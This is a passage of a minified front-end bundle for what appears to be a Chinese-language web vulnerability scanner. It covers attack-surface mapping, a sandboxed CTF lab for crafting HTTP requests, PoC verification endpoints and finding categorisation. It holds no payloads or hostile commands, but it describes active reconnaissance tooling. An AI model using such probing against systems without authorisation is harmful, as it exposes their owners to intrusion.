      <div class="sf-row">
        <div class="sf-field">
          <label>目标 URL</label>
          <input id="sf-url" placeholder="https://example.com" />
        </div>
        <div class="sf-field" style="flex:0 0 auto">
          <button class="sf-btn" id="sf-run">开始测绘</button>
        </div>
      </div>
      <label class="sf-check"><input type="checkbox" id="sf-auth" /> 我已获得该目标的书面授权，允许进行主动探测</label>
      <div class="sf-status" id="sf-status"></div>
    </div>
    <div id="sf-result" style="display:none">
      <div class="sf-card">
        <div class="sf-grid">
          <div class="sf-section"><h4>子域发现 <span class="cnt" id="sf-cnt-sub"></span></h4><div class="sf-list" id="sf-sub"></div></div>
          <div class="sf-section"><h4>开放端口 <span class="cnt" id="sf-cnt-port"></span></h4><div class="sf-list" id="sf-port"></div></div>
          <div class="sf-section"><h4>敏感路径 <span class="cnt" id="sf-cnt-path"></span></h4><div class="sf-list" id="sf-path"></div></div>
          <div class="sf-section"><h4>服务指纹</h4><div class="sf-list" id="sf-fp"></div></div>
        </div>
      </div>
    </div>
  </div>
</div>

<!-- CTF 靶场（真靶场：自己构造请求打进去） -->
<div class="page" id="page-lab">
  <div class="workbench-header">
    <h1 class="workbench-title">CTF 靶场</h1>
    <span class="workbench-subtitle">真漏洞靶站：自己改参数试 payload，拿到 flag 才算过</span>
  </div>
  <div class="lab-intro">
    每关是一个跑在本地的虚拟靶站。请求由你用真实语法构造，服务端也用真实解析器处理
    （真 SQL、真路径归一化、真模板求值、真 XML 实体展开），但文件系统、shell、网络都是靶场自己的
    虚拟层——不会读写你的磁盘，也不会发起任何对外连接。
  </div>
  <div class="lab-overview">
    <span class="lab-overview-label">已通关 <b id="lab-done">--</b></span>
    <div class="lab-prog"><div class="lab-prog-fill" id="lab-prog-fill"></div></div>
    <span class="lab-overview-stat">已覆盖 <b id="lab-cats">0</b> 类漏洞</span>
  </div>
  <div class="lab-layout">
    <div class="lab-side">
      <div class="lab-side-head">
        <span>关卡</span>
        <button class="lab-refresh" id="lab-refresh" title="重新载入">↻</button>
      </div>
      <div id="lab-list" class="lab-list"></div>
    </div>
    <div class="lab-main">
      <div class="lab-head">
        <h2 class="lab-current-title" id="lab-current-title">选择关卡</h2>
        <span class="lab-current-cat" id="lab-current-cat"></span>
      </div>
      <p class="lab-brief" id="lab-brief">从左侧选一关开始。</p>
      <div class="lab-objective" id="lab-objective"></div>

      <div class="lab-live" id="lab-live">
        <div class="lab-live-row">
          <span class="lab-live-label">真实地址</span>
          <code class="lab-live-url" id="lab-live-url">—</code>
          <button class="lab-btn tiny" id="lab-live-copy" title="复制到剪贴板">复制</button>
          <button class="lab-btn tiny" id="lab-live-open" title="在浏览器里打开">打开</button>
        </div>
        <div class="lab-live-row">
          <span class="lab-live-label">站点入口</span>
          <div class="lab-live-links" id="lab-live-links"></div>
        </div>
        <details class="lab-burp" id="lab-burp">
          <summary>用 Burp / curl 打这一关</summary>
          <div class="lab-burp-body">
            <p class="lab-burp-tip">
              这一关是真实 HTTP 服务，下面这段可以直接粘进 Burp 的 Repeater。
              地址里的 <code>&lt;token&gt;</code> 已换成你当前的登录态。
            </p>
            <pre id="lab-burp-text" class="lab-burp-text"></pre>
            <div class="lab-tool-btns">
              <button class="lab-btn" id="lab-burp-copy">复制请求</button>
              <button class="lab-btn" id="lab-burp-copy-hdr">只复制认证头</button>
            </div>
          </div>
        </details>
      </div>

      <div class="lab-section-title">构造请求</div>
      <div class="lab-req-bar">
        <select id="lab-method" class="lab-method">
          <option>GET</option><option>POST</option><option>PUT</option>
          <option>PATCH</option><option>DELETE</option>
        </select>
        <input id="lab-path" class="lab-path" spellcheck="false" placeholder="/path?key=value">
        <button class="lab-btn primary" id="lab-send">发送</button>
        <button class="lab-btn" id="lab-reset" title="清掉这一关的运行时状态">重置靶站</button>
      </div>
      <div class="lab-req-grid">
        <div class="lab-req-col">
          <label class="lab-field-label" for="lab-headers">请求头（每行一个 <code>Key: Value</code>）</label>
          <textarea id="lab-headers" class="lab-textarea" spellcheck="false" rows="4"></textarea>
        </div>
        <div class="lab-req-col">
          <label class="lab-field-label" for="lab-body">请求体</label>
          <textarea id="lab-body" class="lab-textarea" spellcheck="false" rows="4"></textarea>
        </div>
      </div>

      <div class="lab-section-title">响应</div>
      <div class="lab-resp">
        <div class="lab-resp-head"><span id="lab-resp-status">未发送</span></div>
        <pre id="lab-resp-body" class="lab-resp-body placeholder">点「发送」看靶站怎么回你。</pre>
      </div>

      <details class="lab-tool" id="lab-tool">
        <summary>编码工具（Base64 / URL）——构造 payload 用</summary>
        <div class="lab-tool-body">
          <textarea id="lab-tool-input" class="lab-textarea" spellcheck="false" rows="3"
            placeholder="把要编码或解码的内容贴进来"></textarea>
          <div class="lab-tool-btns">
            <button class="lab-btn" id="lab-b64-enc">Base64 编码</button>
            <button class="lab-btn" id="lab-b64-dec">Base64 解码</button>
            <button class="lab-btn" id="lab-url-enc">URL 编码</button>
            <button class="lab-btn" id="lab-url-dec">URL 解码</button>
          </div>
          <pre id="lab-tool-output" class="lab-tool-output placeholder">结果会显示在这里。</pre>
        </div>
      </details>

      <div class="lab-section-title">提交 flag</div>
      <div class="lab-flag-bar">
        <input id="lab-flag-input" class="lab-flag-input" spellcheck="false" placeholder="FLAG{...}">
        <button class="lab-btn primary" id="lab-flag-submit">提交</button>
      </div>
      <div class="lab-status" id="lab-status">改好参数就点「发送」。</div>

      <div class="lab-hint-bar">
        <button class="lab-btn" id="lab-hint-btn">看提示</button>
      </div>
      <div id="lab-hint-list" class="lab-hint-list"></div>
      <div id="lab-result" class="lab-result"></div>
    </div>
  </div>
</div>

<nav class="bottom-nav">

  <button class="nav-item active" data-page="home" onclick="navigateTo('home')">

    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M3 9l9-7 9 7v11a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2z"/><polyline points="9 22 9 12 15 12 15 22"/></svg>

    <span>首页</span>

  </button>

  <button class="nav-item" data-page="scan" onclick="navigateTo('scan')">

    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><circle cx="11" cy="11" r="8"/><line x1="21" y1="21" x2="16.65" y2="16.65"/></svg>

    <span>扫描</span>

  </button>

  <button class="nav-item" data-page="fixer" onclick="navigateTo('fixer')">

    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M14.7 6.3a1 1 0 0 0 0 1.4l1.6 1.6a1 1 0 0 0 1.4 0l3.77-3.77a6 6 0 0 1-7.94 7.94l-6.91 6.91a2.12 2.12 0 0 1-3-3l6.91-6.91a6 6 0 0 1 7.94-7.94l-3.76 3.76z"/></svg>

    <span>修复器</span>

  </button>

  <button class="nav-item" data-page="tickets" onclick="navigateTo('tickets')">

    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M9 11l3 3L22 4"/><path d="M21 12v7a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h11"/></svg>

    <span>工单</span>

  </button>

  <button class="nav-item" data-page="wb" onclick="navigateTo('wb')">

    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M21 15a2 2 0 0 1-2 2H7l-4 4V5a2 2 0 0 1 2-2h14a2 2 0 0 1 2 2z"/></svg>

    <span>AI 工作台</span>

  </button>

  <button class="nav-item" data-page="surface" onclick="navigateTo('surface')">

    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="10"/><polygon points="12 2 22 8.5 22 15.5 12 22 2 15.5 2 8.5 12 2"/><line x1="12" y1="2" x2="12" y2="22"/><line x1="2" y1="12" x2="22" y2="12"/></svg>

    <span>攻击面</span>

  </button>

  <button class="nav-item" data-page="billing" onclick="navigateTo('billing')">

    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="2" y="5" width="20" height="14" rx="2"/><line x1="2" y1="10" x2="22" y2="10"/></svg>

    <span>计费</span>

  </button>

  <button class="nav-item" data-page="lab" onclick="navigateTo('lab')">

    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M12 2L2 7l10 5 10-5-10-5z"/><path d="M2 17l10 5 10-5M2 12l10 5 10-5"/></svg>

    <span>靶场</span>

  </button>

  <button class="nav-item" data-page="audit" onclick="navigateTo('audit')">

    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M12 2l7 4v6c0 5-3.8 9.7-7 10-3.2-.3-7-5-7-10V6l7-4z"/><path d="M9 12l2 2 4-4"/></svg>

    <span>审计</span>

  </button>

  <button class="nav-item" data-page="profile" onclick="navigateTo('profile')">

    <div style="position:relative">

      <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M20 21v-2a4 4 0 0 0-4-4H8a4 4 0 0 0-4 4v2"/><circle cx="12" cy="7" r="4"/></svg>

      <span id="nav-alert-badge" style="display:none;position:absolute;top:-4px;right:-6px;background:var(--danger);color:#fff;font-size:10px;font-weight:700;padding:1px 5px;border-radius:2px;min-width:16px;text-align:center">0</span>

    </div>

    <span>我的</span>

  </button>

</nav>



<!-- 右上角主题切换按钮 -->

<button class="theme-fab" id="theme-fab" onclick="toggleThemeQuick()" aria-label="切换明暗主题" title="切换主题">

  <svg id="theme-icon" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" style="width:20px;height:20px">

    <circle cx="12" cy="12" r="5"/><path d="M12 1v2M12 21v2M4.22 4.22l1.42 1.42M18.36 18.36l1.42 1.42M1 12h2M21 12h2M4.22 19.78l1.42-1.42M18.36 5.64l1.42-1.42"/>

  </svg>

</button>

`;function pt(e){return document.getElementById(e)||null}function bt(e,t){let i=pt(e);i&&(i.textContent=t)}function zn(e,t){let i=pt(e);i&&(i.innerHTML=t)}function Xe(e,t){let i=pt(e);i&&(i.style.display=t)}function w(e){if(e==null)return"";let t=document.createElement("div");return t.appendChild(document.createTextNode(String(e))),t.innerHTML}function we(e){return String(e??"").replace(/'/g,"&#39;").replace(/"/g,"&quot;")}function ut(e){try{return/^https?:\/\//i.test(e)||(e="http://"+e),new URL(e).hostname}catch{return e.replace(/^https?:\/\//i,"").split("/")[0]}}function si(e){return e=parseInt(e,10),isNaN(e)&&(e=0),e>=75?"#73c990":e>=50?"#f0a732":"#c75450"}function ti(e){return e=parseInt(e,10),isNaN(e)&&(e=0),e=Math.max(0,Math.min(100,e)),e>=75?"conic-gradient(#73c990 0% "+e+"%, #334155 "+e+"% 100%)":e>=50?"conic-gradient(#f0a732 0% "+e+"%, #334155 "+e+"% 100%)":"conic-gradient(#c75450 0% "+e+"%, #334155 "+e+"% 100%)"}function Tn(e){return e==="严重"||e==="critical"||e==="高风险"||e==="high"?"high":e==="中风险"||e==="medium"?"medium":"low"}function Ft(e){return navigator.clipboard&&navigator.clipboard.writeText?navigator.clipboard.writeText(e):new Promise((t,i)=>{try{let r=document.createElement("textarea");r.value=e,r.style.position="fixed",r.style.left="-9999px",document.body.appendChild(r),r.select(),document.execCommand("copy"),document.body.removeChild(r),t()}catch(r){i(r)}})}function fi(e){if(!e)return"-";try{const t=new Date(e);if(isNaN(t.getTime()))return e;const i=r=>String(r).padStart(2,"0");return`${t.getFullYear()}-${i(t.getMonth()+1)}-${i(t.getDate())} ${i(t.getHours())}:${i(t.getMinutes())}`}catch{return e}}function Je(e){if(!e)return"未知错误";let t="";return typeof e.error=="string"&&e.error?t=e.error:typeof e.detail=="string"&&e.detail?t=e.detail:Array.isArray(e.detail)&&e.detail.length>0?t=e.detail.map(function(i){return i?typeof i=="string"?i:typeof i.msg=="string"&&i.msg?i.msg:Array.isArray(i.loc)&&i.loc.length?String(i.loc[i.loc.length-1]):"":""}).filter(Boolean).join("；"):typeof e.message=="string"&&e.message?t=e.message:t="请求失败",typeof e.code=="string"&&!t.includes(e.code)&&e.code!=="ERROR"&&(t+="（"+e.code+"）"),e.restricted_code==="restricted"?t+="（该目标类型受限，请确认您拥有合法授权后再扫描）":e.restricted_code==="ownership_required"?t+="，请先完成域名归属验证。":e.restricted_code==="unauthorized"&&(t+="（请先确认您有权扫描该目标）"),t}function gi(e){return e&&e._status===402&&e.code==="PAYMENT_REQUIRED"}function ai(e){return gi(e)?typeof e.message=="string"&&e.message||"额度不足，请充值后再试":""}function kt(e){let t=e&&(e.message||e.error||e.detail)||String(e)||"未知错误";return/timeout|timed out/i.test(t)?"请求超时，请检查网络连接或稍后重试":/network|fetch|internet|offline|failed to fetch|connect/i.test(t)?"网络连接异常，请确认本地后端已启动，或检查防火墙是否拦截了 127.0.0.1:8011":/403|forbidden/i.test(t)?"请求被拒绝，请检查权限或目标授权状态":/404|not found/i.test(t)?"请求的资源不存在，请确认接口或页面地址是否正确":/500|502|503|504|server error/i.test(t)?"服务器暂时不可用，请稍后重试，或重启本地后端后再试":/unauthorized|401|未登录|登录|token|jwt/i.test(t)?"登录状态已过期，请重新登录":/dns|resolve|name or service not known/i.test(t)?"目标域名无法解析，请检查网址是否正确":/connection refused|econnrefused/i.test(t)?"本地服务未启动或端口被占用，请重新打开安装包或检查 8011 端口":t}function fe(e,t){let i=pt(e);i&&(t?(i._originalText=i.textContent,i.textContent="处理中...",i.disabled=!0):(i.textContent=i._originalText||i.textContent,i.disabled=!1))}function qi(e,t,i,r){let s=pt(e);if(!s)return;if(i<=1){s.innerHTML="";return}let a="",o=5,n=Math.max(1,t-Math.floor(o/2)),l=Math.min(i,n+o-1);l-n<o-1&&(n=Math.max(1,l-o+1)),t>1&&(a+='<button class="page-btn" data-page="'+(t-1)+'">上一页</button>');for(let u=n;u<=l;u++)a+='<button class="page-btn '+(u===t?"active":"")+'" data-page="'+u+'">'+u+"</button>";t<i&&(a+='<button class="page-btn" data-page="'+(t+1)+'">下一页</button>'),s.innerHTML=a,s.querySelectorAll(".page-btn").forEach(function(u){u.addEventListener("click",function(){let v=parseInt(this.dataset.page,10);r&&r(v)})})}var Nr={header:"相关响应头",detected:"检测结果",reason:"判断依据",impact:"影响说明",value:"当前值",check_scope:"检测范围",limitation:"检测局限",param:"问题参数",payload:"测试 Payload",url:"问题 URL",path:"暴露路径",status:"响应状态",snippet:"内容片段",library:"组件名称",version:"当前版本",detected_version:"当前版本",min_safe_version:"安全版本",cve:"关联 CVE",missing_flags:"缺失安全标志",redirect_to:"重定向目标",os:"操作系统",body_hint:"响应特征",days_left:"证书剩余天数",method:"检测方法"},Dr=["detected","header","reason","impact","value","check_scope","limitation","param","payload","url","path","status","snippet","library","version","detected_version","min_safe_version","cve","missing_flags","redirect_to","os","body_hint","days_left","method"];function Li(e){if(!e||typeof e!="object")return"";let t=Object.keys(e).filter(function(s){return e[s]!==void 0&&e[s]!==null&&e[s]!==""});if(t.length===0)return"";let i=[];return Dr.forEach(function(s){t.indexOf(s)>=0&&i.push(s)}),t.forEach(function(s){i.indexOf(s)<0&&i.push(s)}),'<div style="margin-top:10px">'+i.map(function(s){let a=Nr[s]||s,o=e[s],n="";if(s==="detected"){let l=o?"#c75450":"#73c990",u=o?"已检测到":"未检测到";n='<span style="color:'+l+';font-weight:600;font-size:12px">'+u+"</span>"}else if(s==="payload")n='<code style="background:#3b0d0d;color:#fecaca;padding:2px 8px;border-radius:2px;font-size:12px;word-break:break-all;border:1px solid rgba(199,84,80,0.35)">'+w(o)+"</code>";else if(s==="url"||s==="path")n='<code style="background:#2b2b2b;padding:2px 8px;border-radius:2px;font-size:12px;word-break:break-all">'+w(o)+"</code>";else if(s==="cve"){let l=String(o),u=l.match(/CVE-\d{4}-\d{4,7}/gi)||[];if(u.length>0){n=u.map(function(d){return'<span style="display:inline-block;background:#c75450;color:#fff;padding:2px 8px;border-radius:2px;font-size:11px;font-weight:700;letter-spacing:0.3px">'+w(d)+"</span>"}).join(" ");let v=l.replace(/CVE-\d{4}-\d{4,7}/gi,"").replace(/[,\s、，；;]+/g," ").trim();v&&(n+=' <span style="font-size:12px;color:var(--text-secondary)">'+w(v)+"</span>")}else n='<span style="display:inline-block;background:#c75450;color:#fff;padding:2px 8px;border-radius:2px;font-size:11px;font-weight:700">'+w(l)+"</span>"}else s==="missing_flags"?n=(Array.isArray(o)?o:[o]).map(function(u){return'<code style="background:rgba(240,167,50,0.1);color:#f0a732;padding:2px 8px;border-radius:2px;font-size:12px">'+w(u)+"</code>"}).join(" "):s==="status"||s==="days_left"?n='<span style="font-weight:600;color:var(--text-primary);font-size:12px">'+w(o)+"</span>":s==="snippet"?n='<code style="background:#1e293b;color:#e2e8f0;padding:6px 8px;border-radius:2px;font-size:11px;word-break:break-all;display:block;white-space:pre-wrap;max-height:160px;overflow:auto">'+w(o)+"</code>":n='<span style="font-size:12px;color:var(--text)">'+w(o)+"</span>";return'<div style="margin-bottom:8px"><span style="display:inline-block;min-width:80px;color:var(--text-secondary);font-size:12px;font-weight:600">'+a+"</span> "+n+"</div>"}).join("")+"</div>"}let Bi=[],Wt=0;const Ur=3,qr=2500;function I(e,t){Bi.push({msg:e,type:t}),In()}function In(){if(Wt>=Ur||Bi.length===0)return;let e=Bi.shift();Wt++;let t=document.getElementById("toast-container");if(!t){Wt--;return}let i=document.createElement("div");i.className="toast";let r="ℹ️";e.type==="error"?r="[错误]":e.type==="success"?r="[成功]":e.type==="warn"&&(r="[警告]");let s=document.createElement("span");s.textContent=r+" ",s.style.marginRight="6px",i.appendChild(s),i.appendChild(document.createTextNode(e.msg)),e.type==="error"?i.classList.add("error"):e.type==="success"&&i.classList.add("success"),t.appendChild(i),requestAnimationFrame(function(){requestAnimationFrame(function(){i.classList.add("show")})}),setTimeout(function(){i.classList.add("hiding"),i.classList.remove("show"),setTimeout(function(){i.parentNode&&i.parentNode.removeChild(i),Wt--,In()},300)},qr)}function Ln(e){return e?String(e).replace(/\/+$/,""):""}function Bn(){const e=[];typeof window<"u"&&window.__CONFIG__&&window.__CONFIG__.api_base_url&&e.push(Ln(window.__CONFIG__.api_base_url));const t=typeof window<"u"&&(window.location.protocol==="tauri:"||window.location.protocol==="asset:"||window.location.hostname==="tauri.localhost");return typeof window<"u"&&(window.location.protocol==="http:"||window.location.protocol==="https:")&&!t&&e.push(""),e.push("http://127.0.0.1:8011"),e.push("http://127.0.0.1:8000"),[...new Set(e)]}const oi=Bn()[0]||"";async function Ye(e){const t=e.headers&&e.headers.get("content-type")||"",r=(await e.text()).trim();if(/^<!doctype\s+html\b/i.test(r)||/^<html[\s>]/i.test(r)||!t.toLowerCase().includes("json")&&r.startsWith("<"))throw new Error("本地后端没有正确响应，请确认安装包内本地服务已启动后重试");if(!r)return{};try{return JSON.parse(r)}catch{throw new Error("本地后端返回了无效数据，请重启安装包后重试")}}function Wr(e){return new Promise(function(t){setTimeout(t,e)})}function Mt(){try{return localStorage.getItem("vs_token")}catch{return null}}function Zr(){try{localStorage.removeItem("vs_token")}catch{}}function me(){return!!Mt()}function An(e){try{localStorage.setItem("vs_role",e||"member")}catch{}}function On(){const e=Mt(),t={"Content-Type":"application/json"};return e&&(t.Authorization="Bearer "+e),t}async function pe(e,t={}){t.headers=Object.assign({},On(),t.headers||{});const i=!!t.skipAuthExpiry,r=Bn(),s=[];for(const u of r){const v=Ln(u),d=v?v+e:e;s.push(d),e.startsWith("/api/")&&!e.startsWith("/api/v1/")&&v&&s.push(v+"/api/v1"+e.slice(4))}let a=null,o=null;const n=s.length>1,l=String(t.method||"GET").toUpperCase();for(const u of s){let v=0;for(;v<2;)try{const d=await fetch(u,t);if(a=d,n&&d.status===404||n&&d.status>=500&&l==="GET"||n&&d.ok&&(d.headers.get("content-type")||"").toLowerCase().includes("text/html"))break;if(d.status===401&&!i){Zr();try{localStorage.removeItem("vs_username")}catch{}throw new Error("登录状态已过期，请重新登录后再继续使用扫描功能")}return d}catch(d){if(o=d,v+=1,v<2){await Wr(250);continue}break}}if(a)return a;throw o&&o.message?new Error("无法连接扫描服务，请确认本地后端已启动"):new Error("无法连接扫描服务，请确认本地后端已启动")}async function Se(e,t){const i=await pe(e,{skipAuthExpiry:!0,method:"POST",body:JSON.stringify(t)}),r=await Ye(i);return r&&typeof r=="object"&&(r._status=i.status,r._statusText=i.statusText),r}async function ye(e){const t=await pe(e),i=await Ye(t);return i&&typeof i=="object"&&(i._status=t.status,i._statusText=t.statusText),i}async function Mn(e){const t=await pe(e,{method:"DELETE"}),i=await Ye(t);return i&&typeof i=="object"&&(i._status=t.status,i._statusText=t.statusText),i}async function Xr(e,t){const i=await pe(e,{method:"PATCH",body:JSON.stringify(t)}),r=await Ye(i);return r&&typeof r=="object"&&(r._status=i.status,r._statusText=i.statusText),r}function Vr(){return ye("/api/config")}function Gr(){return ye("/api/me/credits")}function Jr(e=20,t=0){return ye("/api/usage?limit="+encodeURIComponent(e)+"&offset="+encodeURIComponent(t))}function Kr(e){return Se("/api/scan",e)}function Yr(e=""){return ye("/api/scan/tasks"+(e?"?status="+encodeURIComponent(e):""))}function Qr(e){return Se("/api/scan/tasks/"+encodeURIComponent(e)+"/pause",{})}function es(e){return Se("/api/scan/tasks/"+encodeURIComponent(e)+"/resume",{})}function ts(e){return Se("/api/scan/tasks/"+encodeURIComponent(e)+"/cancel",{})}function is(e){return Se("/api/scan/tasks/"+encodeURIComponent(e)+"/retry",{})}function ns(e){return Se("/api/fix-tickets",e)}function rs(e){return ye("/api/fix-tickets")}function jt(e,t){return Xr("/api/fix-tickets/"+e,t)}function Rn(e){return Mn("/api/fix-tickets/"+e)}function ss(e,t="markdown"){return pe("/api/fix-tickets/"+e+"/export?format="+encodeURIComponent(t),{method:"GET"})}function as(){return ye("/api/fix-tickets/meta/collaborators")}function os(e=50,t=0,i="",r={}){let s="/api/admin/audit-logs?limit="+encodeURIComponent(e)+"&offset="+encodeURIComponent(t);return i&&(s+="&action="+encodeURIComponent(i)),["user_id","username","resource_type","resource_id","status","start_at","end_at"].forEach(function(a){r[a]&&(s+="&"+a+"="+encodeURIComponent(r[a]))}),ye(s)}function ls(){return ye("/api/admin/audit-logs/summary")}function ds(e=30){return ye("/api/admin/dashboard/stats?days="+encodeURIComponent(e))}async function cs(e={}){const t=new URLSearchParams(e).toString(),i=await pe("/api/admin/audit-logs/export"+(t?"?"+t:""),{skipAuthExpiry:!0}),r=await i.text();if(!i.ok){let s="日志导出失败";try{s=JSON.parse(r).detail||s}catch{}throw new Error(s)}return{content:r,filename:"audit-logs.csv"}}function ps(e=50,t=0,i="",r=""){let s="/api/admin/email-logs?limit="+encodeURIComponent(e)+"&offset="+encodeURIComponent(t);return i&&(s+="&email_type="+encodeURIComponent(i)),r&&(s+="&status="+encodeURIComponent(r)),ye(s)}function us(e="",t="",i=""){let r="/api/admin/users?limit=100";return e&&(r+="&query="+encodeURIComponent(e)),t&&(r+="&role="+encodeURIComponent(t)),i!==""&&(r+="&active="+encodeURIComponent(i)),ye(r)}async function Pn(e,t){const i=await pe("/api/admin/users/"+encodeURIComponent(e),{method:"PATCH",headers:{"X-Admin-Confirm":"CONFIRM"},body:JSON.stringify(t)});return Ye(i)}function fs(e){return pe("/api/report/src-export",{method:"POST",body:JSON.stringify(e)})}function gs(e){return Se("/api/finding/verify-reproduce",e)}function vs(e){return Se("/api/finding/verify-poc",e)}function hs(e){return Se("/api/finding/feedback",e)}function ms(){return ye("/api/billing/plans")}function bs(e){return Se("/api/billing/order",e)}function ys(e){return ye("/api/billing/order/"+encodeURIComponent(e))}function xs(e=50,t=0){return ye("/api/billing/recharges?limit="+encodeURIComponent(e)+"&offset="+encodeURIComponent(t))}const ws=(...e)=>typeof window.navigateTo=="function"&&window.navigateTo(...e),li={critical:0,high:1,medium:2,low:3,info:4},Fn={critical:"严重",high:"高危",medium:"中危",low:"低危",info:"信息"},jn={critical:"high",high:"high",medium:"medium",low:"low",info:"info"},Hn={sqli:"SQL 注入",xss:"跨站脚本",csrf:"跨站请求伪造",ssti:"模板注入",open_redirect:"开放重定向",cmdi:"命令注入",traversal:"路径遍历",deserialization:"不安全反序列化",ssrf:"服务端请求伪造",xxe:"XML 外部实体注入",idor:"不安全直接对象引用",info_leak:"信息泄露",auth_weakness:"认证薄弱",bruteforce_protection:"防爆破不足",unauthorized_access:"未授权访问",api_auth_missing:"API 鉴权缺失",sensitive_config_exposure:"敏感配置泄露",clickjacking:"点击劫持",file_upload:"不安全文件上传",logic_bypass:"业务逻辑绕过",sri_missing:"SRI 完整性缺失",supply_chain_exposure:"供应链风险"},ks=[{label:"公开暴露面",types:new Set(["discovery_exposure","well_known_exposure","exposed_endpoint","backup_exposure","sensitive_path","sensitive_config_exposure","directory_listing","server_exposure","info_leak","passive_exposure","api_surface_exposure"]),keywords:["敏感路径","敏感文件","备份","目录","信息泄露","source map","调试","公开","well-known","api 文档","swagger","openapi","metrics","actuator","console","phpinfo"]},{label:"配置与响应头",types:new Set(["header_missing","cookie_security","cors_misconfig","csp_weakness","trace_method","ssl"]),keywords:["CSP","Cookie","CORS","HSTS","X-Frame-Options","TRACE","TLS","HTTPS"]},{label:"认证与授权",types:new Set(["csrf","auth_weakness","bruteforce_protection","api_auth_missing","broken_access_control","idor","unauthorized_access","logic_bypass","clickjacking"]),keywords:["认证","授权","登录","越权","权限","爆破","CSRF","IDOR","劫持"]},{label:"注入与输入验证",types:new Set(["sqli","ssti","reflected_xss","xxe","cmdi","traversal","ssrf","open_redirect","deserialization"]),keywords:["注入","XSS","XXE","命令","遍历","SSRF","重定向","反序列化"]},{label:"组件与供应链",types:new Set(["outdated_component","supply_chain_exposure"]),keywords:["组件","框架","版本","CVE","供应链","第三方资源","明文资源"]}],cn={公开暴露面:0,配置与响应头:1,认证与授权:2,注入与输入验证:3,组件与供应链:4,其他风险:5};let Oe=[],Rt=0,yt="generic",je=null,Wi="",at=!1,$n=0,ii={total:0,fp_count:0};function _s(e){if(!e||!Array.isArray(e.findings)||e.findings.length===0)return!1;const t=e.findings[0];return t&&typeof t=="object"&&"id"in t&&"severity"in t&&"evidence"in t}function Nn(e){const t=String((e==null?void 0:e.type)||(e==null?void 0:e.vulnerability_type)||"").toLowerCase(),i=[e==null?void 0:e.name,e==null?void 0:e.title,e==null?void 0:e.summary,e==null?void 0:e.description,t].filter(Boolean).join(" ").toLowerCase();for(const r of ks)if(r.types.has(t)||r.keywords.some(s=>i.includes(s.toLowerCase())))return r.label;return"其他风险"}function Dn(e){const t=new Map;return(e||[]).forEach(i=>{const r=Nn(i);t.has(r)||t.set(r,{label:r,items:[],counts:{critical:0,high:0,medium:0,low:0,info:0}});const s=t.get(r);s.items.push(i);const a=String((i==null?void 0:i.severity)||"info").toLowerCase();s.counts[Object.prototype.hasOwnProperty.call(s.counts,a)?a:"info"]+=1}),Array.from(t.values()).sort((i,r)=>{const s=["critical","high","medium","low","info"].find(n=>(i.counts[n]||0)>0)||"info",a=["critical","high","medium","low","info"].find(n=>(r.counts[n]||0)>0)||"info",o=(li[s]??99)-(li[a]??99);return o!==0?o:r.items.length!==i.items.length?r.items.length-i.items.length:(cn[i.label]??99)-(cn[r.label]??99)})}function Ss(e){const t=Dn(e);if(t.length===0)return"";const i=t.slice(0,4).map(r=>{const s=r.counts,a=["critical","high","medium","low","info"].find(n=>(s[n]||0)>0)||"info";return`
      <div class="${a==="critical"||a==="high"?"surface-card critical":a==="medium"?"surface-card medium":"surface-card low"}">
        <div class="surface-card-head">
          <span class="surface-card-title">${w(r.label)}</span>
          <span class="surface-card-badge">${w(a)}</span>
        </div>
        <div class="surface-card-count">${r.items.length}</div>
        <div class="surface-card-detail">严重 ${s.critical} / 高危 ${s.high} / 中危 ${s.medium} / 低危 ${s.low} / 信息 ${s.info}</div>
      </div>
    `}).join("");return`
    <div class="src-surface-overview fade-in-up">
      <div class="src-surface-overview-head">
        <div>
          <div class="src-surface-overview-title">风险面总览</div>
          <div class="src-surface-overview-subtitle">建议先查看风险面分布，再进入问题明细与证据详情。</div>
        </div>
        <div class="src-surface-overview-pill">${t.length} 个风险面</div>
      </div>
      <div class="src-surface-grid">${i}</div>
    </div>
  `}function Es(e,t){const i=Dn(e);if(i.length===0)return{managementSummary:"当前未发现需要升级处理的风险面，可作为本次版本的基线记录。",priorities:["继续保持现有安全基线，并在后续版本变更后复扫确认。","将当前结果与修复记录一并留档，便于后续验收比对。","对新增页面、接口和第三方资源保持持续监控。"]};const r=i.slice(0,3).map(l=>{const u=l.counts,v=["critical","high","medium","low","info"].find(d=>(u[d]||0)>0)||"info";return`${l.label}${l.items.length}项，最高${v}`}),s=t.fp_count||0,a="当前主要风险面集中在 "+r.join("；")+"。结果已按可信度和验证状态分层，可直接用于客户沟通与整改排期。",n=[(t.critical||0)+(t.high||0)>0?"先关闭严重和高危项，优先收口已经暴露到公网边界的入口与配置缺口。":"先处理中危项和集中风险面，避免问题在后续版本中继续扩散。","再对已验证项完成修复、回归和留档，确保这次整改可以复测、可以交付。",s>0?"最后安排建议复核项的人工确认，区分真实问题与防护页、软 404 等干扰信号。":"最后把本次结果沉淀为安全基线，作为后续版本对比和验收依据。"];return{managementSummary:a,priorities:n}}function Un(e){e=e||{},!e.scan_id&&e.id&&(e.scan_id=e.id),Oe=Ts(e.findings||[]),Rt=0,yt="generic",at=!1,je=e.scan_id||null,Wi=e.url||"",$n=typeof 